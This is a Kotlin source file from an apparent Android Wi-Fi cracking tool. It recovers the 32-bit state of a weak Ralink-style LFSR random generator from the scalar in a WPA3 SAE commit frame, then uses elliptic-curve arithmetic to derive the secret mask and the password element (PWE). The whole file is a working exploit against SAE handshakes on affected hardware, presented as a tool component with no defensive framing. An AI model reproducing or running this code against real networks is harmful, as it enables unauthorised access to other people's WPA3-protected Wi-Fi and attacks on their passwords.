package li.power.app.wifitandroid.crack

import li.power.app.wifitandroid.dot11.SaeCommit
import java.math.BigInteger

data class SaePweRecovery(
    val state: Long, val mask: BigInteger, val pweX: BigInteger, val pweY: BigInteger
)

object SaeRecovery {
    val P: BigInteger = BigInteger("ffffffff00000001000000000000000000000000ffffffffffffffffffffffff", 16)
    val N: BigInteger = BigInteger("ffffffff00000000ffffffffffffffffbce6faada7179e84f3b9cac2fc632551", 16)
    private val A: BigInteger = P.subtract(BigInteger.valueOf(3))
    private val B: BigInteger = BigInteger("5ac635d8aa3a93e7b3ebbd55769886bc651d06b0cc53b0f63bce3c3e27d2604b", 16)
    private val MASK256: BigInteger = BigInteger.ONE.shiftLeft(256).subtract(BigInteger.ONE)
    private val RALINK_TAP: Int = 0x80000057.toInt()
    private const val MAX_UNSIGNED = 0xFFFFFFFFL

    data class Pt(val x: BigInteger, val y: BigInteger)

    private fun modInv(v: BigInteger): BigInteger = v.modInverse(P)

    fun pointDouble(pt: Pt?): Pt? {
        if (pt == null) return null
        if (pt.y == BigInteger.ZERO) return null
        val slope = BigInteger.valueOf(3).multiply(pt.x).multiply(pt.x).add(A).multiply(modInv(BigInteger.TWO.multiply(pt.y))).mod(P)
        val dx = slope.multiply(slope).subtract(BigInteger.TWO.multiply(pt.x)).mod(P)
        return Pt(dx, slope.multiply(pt.x.subtract(dx)).subtract(pt.y).mod(P))
    }

    fun pointAdd(left: Pt?, right: Pt?): Pt? {
        if (left == null) return right
        if (right == null) return left
        if (left.x == right.x) {
            if (left.y.add(right.y).mod(P) == BigInteger.ZERO) return null
            return pointDouble(left)
        }
        val slope = right.y.subtract(left.y).multiply(modInv(right.x.subtract(left.x))).mod(P)
        val sx = slope.multiply(slope).subtract(left.x).subtract(right.x).mod(P)
        return Pt(sx, slope.multiply(left.x.subtract(sx)).subtract(left.y).mod(P))
    }

    fun pointMultiply(scalarIn: BigInteger, point: Pt?): Pt? {
        var scalar = scalarIn
        var product: Pt? = null
        var addend = point
        while (scalar > BigInteger.ZERO) {
            if (scalar.testBit(0)) product = pointAdd(product, addend)
            addend = pointDouble(addend)
            scalar = scalar.shiftRight(1)
        }
        return product
    }

    fun pointNegate(pt: Pt): Pt = Pt(pt.x, pt.y.negate().mod(P))

    fun pweFromCommit(mask: BigInteger, element: Pt): Pt? {
        val inv = mask.modInverse(N)
        return pointMultiply(inv, pointNegate(element))
    }

    private fun ralinkStepForward(state: Int): Pair<Int, Int> {
        return if ((state and 1) != 0) Pair(1, ((state xor RALINK_TAP) ushr 1) or 0x80000000.toInt())
        else Pair(0, state ushr 1)
    }

    private fun ralinkReadByteForward(stateIn: Int): Pair<Int, Int> {
        var state = stateIn; var byte = 0
        repeat(8) {
            val (bit, ns) = ralinkStepForward(state)
            state = ns
            byte = (byte shl 1) or bit
        }
        return Pair(byte, state)
    }

    fun ralinkForwardStream(state: Int, nbytes: Int): ByteArray {
        var s = state
        val out = ByteArray(nbytes)
        for (i in 0 until nbytes) {
            val (byte, ns) = ralinkReadByteForward(s)
            out[i] = byte.toByte(); s = ns
        }
        return out
    }

    private fun randAndMask(state: Int): Pair<BigInteger, BigInteger> {
        val stream = ralinkForwardStream(state, 64)
        return Pair(BigInteger(1, stream.copyOfRange(0, 32)), BigInteger(1, stream.copyOfRange(32, 64)))
    }

    private fun scalarOf(rand: BigInteger, mask: BigInteger): BigInteger {
        var total = rand.add(mask)
        if (total >= N) total = total.subtract(N).and(MASK256)
        return total
    }

    private val columns: Array<Pair<BigInteger, BigInteger>> by lazy {
        Array(32) { bit -> randAndMask(1 shl bit) }
    }
    private val randCoef: Array<BigInteger> by lazy {
        Array(256) { bit ->
            var v = BigInteger.ZERO
            for (sb in 0 until 32) if (columns[sb].first.testBit(bit)) v = v.setBit(sb)
            v
        }
    }
    private val maskCoef: Array<BigInteger> by lazy {
        Array(256) { bit ->
            var v = BigInteger.ZERO
            for (sb in 0 until 32) if (columns[sb].second.testBit(bit)) v = v.setBit(sb)
            v
        }
    }

    private fun addEquation(eqIn: Map<Int, Pair<Int, Int>>, coefIn: Int, valueIn: Int): Map<Int, Pair<Int, Int>>? {
        var coef = coefIn; var value = valueIn
        var eq = eqIn
        while (coef != 0) {
            val pivot = 31 - Integer.numberOfLeadingZeros(coef)
            val p = eq[pivot]
            if (p == null) {
                val copy = HashMap(eq)
                copy[pivot] = Pair(coef, value)
                return copy
            }
            coef = coef xor p.first
            value = value xor p.second
        }
        return if (value != 0) null else eq
    }

    private fun solve(eq: Map<Int, Pair<Int, Int>>): Int {
        var state = 0
        for (pivot in eq.keys.sorted()) {
            val (coef, value) = eq[pivot]!!
            val known = coef and state and (1 shl pivot).inv()
            state = state or ((value xor (Integer.bitCount(known) and 1)) shl pivot)
        }
        return state
    }

    private fun searchCarries(total: BigInteger, bit: Int, carry: Int, eq: Map<Int, Pair<Int, Int>>, depth: Int = 0): Int? {
        if (eq.size == 32) {
            val state = solve(eq)
            val (rand, mask) = randAndMask(state)
            return if (rand.add(mask) == total) state else null
        }
        if (bit == 256) return null
        if (depth > 400) return null
        val totalBit = if (total.testBit(bit)) 1 else 0
        val ext = addEquation(eq, randCoef[bit].xor(maskCoef[bit]).toInt(), totalBit xor carry) ?: return null
        if ((totalBit xor carry) != 0) return searchCarries(total, bit + 1, carry, ext, depth + 1)
        for (rb in 0..1) {
            val guessed = addEquation(ext, randCoef[bit].toInt(), rb) ?: continue
            searchCarries(total, bit + 1, rb, guessed, depth + 1)?.let { return it }
        }
        return null
    }

    fun recoverState(scalar: BigInteger): Int? {
        val candidates = ArrayList<BigInteger>()
        candidates.add(scalar.add(N))
        if (scalar < N) candidates.add(scalar)
        for (total in candidates) {
            val st = searchCarries(total, 0, 0, emptyMap())
            if (st != null) return st
        }
        return null
    }

    fun recover(commit: SaeCommit): SaePweRecovery? {
        val state = recoverState(commit.scalar) ?: return null
        val (rand, mask) = randAndMask(state)
        if (scalarOf(rand, mask) != commit.scalar) return null
        val pwe = pweFromCommit(mask, Pt(commit.elementX, commit.elementY)) ?: return null
        return SaePweRecovery(state.toLong() and MAX_UNSIGNED, mask, pwe.x, pwe.y)
    }

    fun ralinkForwardStream(state: Long, nbytes: Int): ByteArray = ralinkForwardStream(state.toInt(), nbytes)
}
